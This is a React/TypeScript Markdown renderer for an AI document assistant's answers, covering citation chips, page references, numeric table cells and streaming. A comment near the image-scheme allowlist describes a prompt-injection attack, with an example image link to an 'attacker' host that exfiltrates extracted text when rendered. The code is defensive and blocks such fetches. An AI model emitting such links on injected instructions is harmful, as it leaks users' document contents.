import {
  createContext,
  memo,
  useContext,
  useMemo,
  type ClipboardEvent as ReactClipboardEvent,
  type CSSProperties,
  type HTMLAttributes,
  type MouseEvent as ReactMouseEvent,
  type ReactNode,
} from "react";
import ReactMarkdown, { defaultUrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";
import { askToOpenLink } from "../lib/open-link";
import { isSafeLink, schemeOf } from "../lib/safe-link";
import type { AnchorHTMLAttributes, ImgHTMLAttributes } from "react";
import { focusReader } from "../lib/preview-actions";
import { useStreamingReveal } from "../hooks/useStreamingReveal";
import { remarkPageRefs, PAGE_REF_SCHEME } from "../lib/remark-page-refs";
import {
  remarkCitations,
  parseCitationUrl,
  CITATION_SCHEME,
  NOT_IN_DOCUMENT_CLASS,
  type CitationLink,
} from "../lib/remark-citations";
import { copyWithFormulas, hideOpenFormula, openFormulaAt } from "../lib/formula-text";
import { MATH_CLASS, remarkMath, remarkMathPunctuation } from "../lib/remark-math";
import { Formula } from "./Formula";
import { useI18n } from "../i18n";
import { settleOpenMarkup } from "../lib/open-markup";
import { hideOpenCitation } from "../lib/citations";
import { cachedCitationCheck, withClaim } from "../lib/citation-check";
import { citationLevel } from "../lib/trust-level";
import { useCitationCheckSelector } from "../hooks/useCitationChecks";
import { CitationChip, CitationContext } from "./CitationChip";

/** Handler that jumps the preview to a page when a page citation is clicked. */
export const PageRefContext = createContext<((page: number) => void) | null>(null);

function PageRefLink({ page, children }: { page: number; children: ReactNode }) {
  const onJump = useContext(PageRefContext);
  if (!onJump || !Number.isFinite(page)) return <>{children}</>;
  return (
    // raw-button: an inline affordance inside a sentence — it has to read as text, not as a control
    <button type="button" className="page-ref-link" onClick={() => (onJump(page), focusReader())}>
      {children}
    </button>
  );
}

interface MarkdownProps {
  children: string;
  /** When true, completed paragraphs are parsed once; the tail re-parses on each update. */
  live?: boolean;
}

// Shared with the PDF link layer: document URLs and model-authored URLs are
// both untrusted, and both go through the same gate.
// http(s) is deliberately absent: model-authored markdown must never auto-fetch
// a remote URL. A prompt-injected document could make the model emit
// ![x](https://attacker/?d=<extracted text>) and exfiltrate on render.
const SAFE_IMG_SCHEMES = ["asset:", "data:"];

// Citations before page references: a marker becomes a link first, and
// `remarkPageRefs` leaves links alone.
const remarkPlugins = [remarkGfm, remarkMath, remarkCitations, remarkPageRefs, remarkMathPunctuation];
const fastTailPlugins = [remarkMath, remarkCitations, remarkPageRefs, remarkMathPunctuation];
const GFM_SYNTAX_RE = /[|~^[\]]|https?:|www\./i;

/**
 * Let the page-citation scheme survive react-markdown's URL sanitizer.
 *
 * `defaultUrlTransform` returns "" for any protocol outside its allowlist
 * (http, https, mailto, tel, …), and `pagewise-page:` is not on it. So every
 * link `remarkPageRefs` produced arrived at SafeAnchor with an empty href,
 * missed the scheme branch, failed `isSafeLink`, and rendered as a bare
 * <span> — "See page 2" stayed as plain text in every answer the assistant
 * ever gave, and clicking a citation to jump the preview did nothing.
 *
 * Nothing failed loudly. remarkPageRefs' own tests pass: they assert the mdast
 * transform, which was always correct. The loss happened one layer below them,
 * between the plugin and the anchor renderer.
 *
 * Everything else still goes through the sanitizer unchanged — this widens the
 * allowlist by exactly one internal scheme that never leaves the app.
 */
const urlTransform = (url: string) =>
  url.startsWith(PAGE_REF_SCHEME) || url.startsWith(CITATION_SCHEME) ? url : defaultUrlTransform(url);

/** The plain text of a cell's children, for the numeric-column test below. */
function textOf(children: ReactNode): string {
  if (typeof children === "string" || typeof children === "number") return String(children);
  if (Array.isArray(children)) return children.map(textOf).join("");
  if (children && typeof children === "object" && "props" in children) {
    return textOf((children as { props?: { children?: ReactNode } }).props?.children);
  }
  return "";
}

/**
 * Does this cell hold a number, and nothing else worth reading?
 *
 * CSS cannot tell a numeric column from a prose one, so the alignment is
 * decided here instead: currency, sign, thousands separators, percent, and a
 * short unit are allowed; anything with letters in the value (a date, a name, a
 * phrase) is not, because right-aligning "as agreed" is worse than leaving it.
 */
function isNumericCell(children: ReactNode): boolean {
  const text = textOf(children).trim();
  if (!text || text.length > 24) return false;
  return /^[¥$€£₩]?\s*-?\d[\d,._\s]*\s*%?$/.test(text);
}

type CellProps = { children?: ReactNode; node?: unknown };

function TableCell({ children, node: _node, className, ...rest }: CellProps & { className?: string }) {
  const numeric = isNumericCell(children);
  return (
    <td {...rest} className={[className, numeric ? "md-num" : ""].filter(Boolean).join(" ") || undefined}>
      {children}
    </td>
  );
}

function TableHeadCell({ children, node: _node, className, ...rest }: CellProps & { className?: string }) {
  const numeric = isNumericCell(children);
  return (
    <th {...rest} className={[className, numeric ? "md-num" : ""].filter(Boolean).join(" ") || undefined}>
      {children}
    </th>
  );
}

/**
 * A wrapper that scrolls, so a wide table scrolls itself rather than the panel
 * (or the window) — the failure a fixed-width reading column would otherwise
 * make routine.
 */
function TableWrap({ children, node: _node, ...rest }: CellProps) {
  return (
    <div className="md-table-wrap">
      <table {...rest}>{children}</table>
    </div>
  );
}

/** The markers after the first of a claim's group, parsed from its span's `data-cites`. */
function laterCitations(cites: string | undefined): CitationLink[] {
  if (!cites) return [];
  return cites
    .split(" ")
    .slice(1)
    .map(parseCitationUrl)
    .filter((link): link is CitationLink => link !== null);
}

/** Whether a chip drawn for `link` would be red — the chip's own reading, from the store. */
function chipNotFound(path: string, link: CitationLink): boolean {
  const read = withClaim(cachedCitationCheck(path, link), link.claim ?? "", link.quote, path, link.siblings);
  return citationLevel(read?.status ?? "pending") === "notFound";
}

const NOT_FOUND_STYLE: CSSProperties = {
  textDecoration: "underline dashed var(--danger)",
  textDecorationThickness: "1px",
  textUnderlineOffset: "3px",
};

/**
 * The sentence a group of citations supports, drawn in doubt when a chip after
 * the first is red (the stylesheet's `:has(+ .cite-level-notFound)` covers the
 * first, the only one adjacent to the span).
 *
 * Until 42.x this walked its sibling chips' DOM classes on every check that
 * landed anywhere — every claim of every answer, per check — and could read a
 * chip before it had re-rendered with the new level, leaving a stale
 * underline. It now reads the same checks the chips read, subscribed to those
 * citations alone, and derives the state from the results themselves.
 */
function CiteClaimSpan({
  children,
  className,
  node: _node,
  "data-cites": cites,
  "data-tex": tex,
  "data-display": display,
  ...rest
}: HTMLAttributes<HTMLSpanElement> & { node?: unknown; "data-cites"?: string; "data-tex"?: string; "data-display"?: string }) {
  if (className === MATH_CLASS && tex !== undefined) return <Formula tex={tex} display={display === "true"} />;
  if (typeof className === "string" && className.split(/\s+/).includes(NOT_IN_DOCUMENT_CLASS)) {
    return <NotInDocumentMark className={className} />;
  }
  return (
    <CiteClaimSpanInner className={className} data-cites={cites} {...rest}>
      {children}
    </CiteClaimSpanInner>
  );
}

/** `〔—〕`: the assistant says the document does not contain this (v44). Not a source, so not a button. */
function NotInDocumentMark({ className }: { className: string }) {
  const { t } = useI18n();
  const label = t("cite.notInDocument");
  return (
    <span className={className} role="note" title={label} aria-label={label}>
      —
    </span>
  );
}

function CiteClaimSpanInner({
  children,
  className,
  "data-cites": cites,
  ...rest
}: HTMLAttributes<HTMLSpanElement> & { "data-cites"?: string }) {
  const env = useContext(CitationContext);
  const isCiteClaim = typeof className === "string" && className.split(/\s+/).includes("cite-claim");
  const later = useMemo(() => (isCiteClaim ? laterCitations(cites) : []), [isCiteClaim, cites]);
  // The chips read their co-citations' checks as well (`withClaim`).
  const watched = useMemo(() => later.flatMap((link) => [link, ...(link.siblings ?? [])]), [later]);
  const path = env && later.length > 0 ? env.path : null;
  const notFound = useCitationCheckSelector(path, watched, () =>
    path ? later.some((link) => chipNotFound(path, link)) : false,
  );

  return (
    <span
      {...rest}
      className={className}
      data-cite-not-found={notFound ? "true" : undefined}
      style={notFound ? NOT_FOUND_STYLE : undefined}
    >
      {children}
    </span>
  );
}

const markdownComponents = {
  a: SafeAnchor,
  img: SafeImg,
  span: CiteClaimSpan,
  table: TableWrap,
  td: TableCell,
  th: TableHeadCell,
};

/** Every way to follow a link asks first (54.0): a click, Return on it, and the middle button, which is no click. */
function opening(target: string): Pick<AnchorHTMLAttributes<HTMLAnchorElement>, "onClick" | "onAuxClick"> {
  const ask = (e: ReactMouseEvent) => {
    e.preventDefault();
    // Linked images ([![alt](img)](url)) nest inside SafeAnchor — without
    // this, one click would bubble up and ask about BOTH URLs.
    e.stopPropagation();
    askToOpenLink(target);
  };
  return { onClick: ask, onAuxClick: (e) => e.button === 1 && ask(e) };
}

function SafeAnchor({
  href,
  children,
  node: _node,
  ...rest
}: AnchorHTMLAttributes<HTMLAnchorElement> & { node?: unknown }) {
  const target = typeof href === "string" ? href : "";
  if (target.startsWith(CITATION_SCHEME)) {
    const link = parseCitationUrl(target);
    return link ? <CitationChip link={link}>{children}</CitationChip> : <>{children}</>;
  }
  if (target.startsWith(PAGE_REF_SCHEME)) {
    const page = parseInt(target.slice(PAGE_REF_SCHEME.length), 10);
    return <PageRefLink page={page}>{children}</PageRefLink>;
  }
  if (!isSafeLink(target)) {
    return <span {...rest}>{children}</span>;
  }

  return (
    <a
      {...rest}
      href={target}
      {...opening(target)}
    >
      {children}
    </a>
  );
}

function SafeImg({
  src,
  alt,
  node: _node,
  ...rest
}: ImgHTMLAttributes<HTMLImageElement> & { node?: unknown }) {
  const target = typeof src === "string" ? src : "";
  const scheme = schemeOf(target);
  // Remote images render as a click-to-open link instead of auto-fetching
  // (fetching would leak whatever the URL encodes without any user action).
  if (scheme === "https:" || scheme === "http:") {
    return (
      <a
        href={target}
        {...opening(target)}
      >
        {alt?.trim() || target}
      </a>
    );
  }
  if (!scheme || !SAFE_IMG_SCHEMES.includes(scheme)) return null;
  return <img {...rest} alt={alt} src={target} referrerPolicy="no-referrer" loading="lazy" />;
}

/**
 * Split at the last completed paragraph outside fenced code blocks so streaming
 * only re-parses the tail.
 */
export function splitStreamingMarkdown(text: string): { stable: string; tail: string } {
  let inFence = false;
  let lastSafeSplit = -1;
  let offset = 0;

  const lines = text.split("\n");
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i]!;
    const trimmed = line.trimStart();
    if (trimmed.startsWith("```")) {
      inFence = !inFence;
    }

    offset += line.length;
    if (i < lines.length - 1) {
      // A blank line inside a displayed formula does not end it (50.0).
      if (!inFence && line === "" && i > 0 && lines[i - 1] !== "" && openFormulaAt(text.slice(Math.max(0, lastSafeSplit), offset)) < 0) {
        lastSafeSplit = offset;
      }
      offset += 1;
    }
  }

  if (lastSafeSplit === -1) return { stable: "", tail: text };
  return {
    stable: text.slice(0, lastSafeSplit).replace(/\n+$/, ""),
    tail: text.slice(lastSafeSplit).replace(/^\n+/, ""),
  };
}

const ParsedMarkdown = memo(function ParsedMarkdown({ text }: { text: string }) {
  if (!text) return null;
  return (
    <ReactMarkdown remarkPlugins={remarkPlugins} components={markdownComponents} urlTransform={urlTransform}>
      {text}
    </ReactMarkdown>
  );
});

// The streaming tail re-parses on every chunk. Unwrap the paragraph wrapper so
// inline markup (bold, italic, code, links) renders live and stays inline next
// to the blinking caret — otherwise raw `**`/`_`/`` ` `` characters flicker in
// the tail until the paragraph closes and moves into the stable block above.
const tailComponents = {
  ...markdownComponents,
  p: ({ children }: { children?: ReactNode }) => <>{children}</>,
};

const ParsedTail = memo(function ParsedTail({ text }: { text: string }) {
  if (!text) return null;
  const plugins = GFM_SYNTAX_RE.test(text) ? remarkPlugins : fastTailPlugins;
  return (
    <ReactMarkdown remarkPlugins={plugins} components={tailComponents} urlTransform={urlTransform}>
      {text}
    </ReactMarkdown>
  );
});

const copyFormulas = (e: ReactClipboardEvent<HTMLElement>) => copyWithFormulas(e.nativeEvent, e.currentTarget);

function MarkdownInner({ children, live = false }: MarkdownProps) {
  const revealed = useStreamingReveal(children, live);
  const { stable, tail } = useMemo(() => {
    if (!live) return { stable: "", tail: revealed };
    const split = splitStreamingMarkdown(revealed);
    // Half a citation marker, or half a formula, is noise until it closes.
    return { stable: split.stable, tail: settleOpenMarkup(hideOpenFormula(hideOpenCitation(split.tail))) };
  }, [revealed, live]);

  if (!live) {
    return (
      <div className="markdown" onCopy={copyFormulas}>
        {/* An answer stopped inside a marker ends before it (54.0). */}
        <ParsedMarkdown text={hideOpenCitation(children)} />
      </div>
    );
  }

  return (
    <div className="markdown markdown-streaming" onCopy={copyFormulas}>
      {stable ? <ParsedMarkdown text={stable} /> : null}
      {tail ? (
        <span className="markdown-stream-tail">
          <ParsedTail text={tail} />
          <span className="markdown-stream-caret" aria-hidden />
        </span>
      ) : null}
    </div>
  );
}

export const Markdown = memo(MarkdownInner, (prev, next) => {
  if (prev.live !== next.live) return false;
  return prev.children === next.children;
});
